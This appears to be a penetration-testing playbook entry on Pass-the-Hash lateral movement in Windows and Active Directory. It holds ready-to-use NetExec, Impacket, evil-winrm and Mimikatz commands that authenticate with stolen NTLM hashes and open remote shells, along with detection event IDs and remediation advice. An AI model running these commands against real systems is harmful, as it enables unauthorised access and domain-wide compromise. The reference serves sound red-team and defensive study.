---
id: LM-PASS-THE-HASH
title: "Pass-the-Hash (PtH)"
category: lateral-movement
attack: ["T1550.002"]
platforms: ["windows", "ad"]
tags: ["ntlm", "smb", "impacket", "mimikatz", "credentials"]
tools: ["impacket", "netexec", "crackmapexec", "mimikatz", "evil-winrm"]
risk: medium
---
# Pass-the-Hash (PtH)

> **ATT&CK:** T1550.002 · **Category:** Lateral Movement · **Platforms:** windows, ad · **OPSEC risk:** medium

## Overview

Pass-the-Hash reuses a captured NTLM (NT) password hash to authenticate as a user without ever cracking the plaintext, because NTLM authentication proves knowledge of the hash itself. On an engagement you use it after dumping local SAM/LSASS hashes (e.g. from a compromised workstation) to move laterally to other hosts where the same account is a local admin — the classic path when a single local-admin password is shared across a fleet. It is a cornerstone of AD lateral movement and often the quickest route to domain-wide spread.

## Commands

```bash
# Validate the NT hash against SMB and flag '(Pwn3d!)' if the account is local admin (NetExec, the maintained CrackMapExec successor).
netexec smb <TARGET> -u <USER> -H <HASH>
# Same via legacy CrackMapExec; -x runs a command when the account has admin rights.
crackmapexec smb <TARGET> -u <USER> -H <HASH> -x whoami
# PtH to a SYSTEM shell over SMB; the empty field before ':' is the (unused) LM hash.
impacket-psexec -hashes :<HASH> <DOMAIN>/<USER>@<TARGET>
# Quieter PtH shell over WMI/DCOM — no service created (see LM-WMI-EXEC).
impacket-wmiexec -hashes :<HASH> <DOMAIN>/<USER>@<TARGET>
# PtH over WinRM (5985/5986) for an interactive PowerShell session.
evil-winrm -i <TARGET> -u <USER> -H <HASH>
# Mimikatz: inject the hash into a new logon session (logon type 9, NewCredentials) and spawn a process that authenticates with it.
sekurlsa::pth /user:<USER> /domain:<DOMAIN> /ntlm:<HASH> /run:cmd.exe
```

## Detection & OPSEC

PtH forces NTLM authentication, so the key tell is NTLM where Kerberos is expected. On the authenticating DC look for Event ID 4776 (NTLM credential validation); on the target, 4624 logon type 3 (network) — or type 9 (NewCredentials) specifically for Mimikatz sekurlsa::pth / runas /netonly, which is a strong indicator. 4648 (explicit credential logon) often appears on the source host. Correlate the same account hitting many hosts in a short window, NTLM auth from non-service accounts, and local-admin logons originating from workstations. impacket-psexec additionally generates service-install noise (see LM-PSEXEC-SMB). Overall moderately detectable: the auth itself blends with normal NTLM traffic, but the fan-out pattern and logon-type-9 events are distinctive. Baseline which accounts legitimately use NTLM and alert on deviations.

## Remediation

Deploy LAPS/Windows LAPS so every machine has a unique local-admin password, killing hash reuse. Enforce a tiered administration model and 'Deny log on' GPOs so Tier-0 accounts never authenticate to workstations. Add privileged users to the Protected Users group and enable Credential Guard to stop NTLM-hash harvesting from LSASS. Disable or audit NTLM (Restrict NTLM policies) and prefer Kerberos. Restrict local-admin membership, block lateral SMB between workstations with host firewalls, and alert in the SIEM on 4776 anomalies, 4624 logon-type-9 events, and single-account fan-out across many hosts.

## References

- https://attack.mitre.org/techniques/T1550/002/
- https://book.hacktricks.xyz/windows-hardening/ntlm
- https://github.com/fortra/impacket

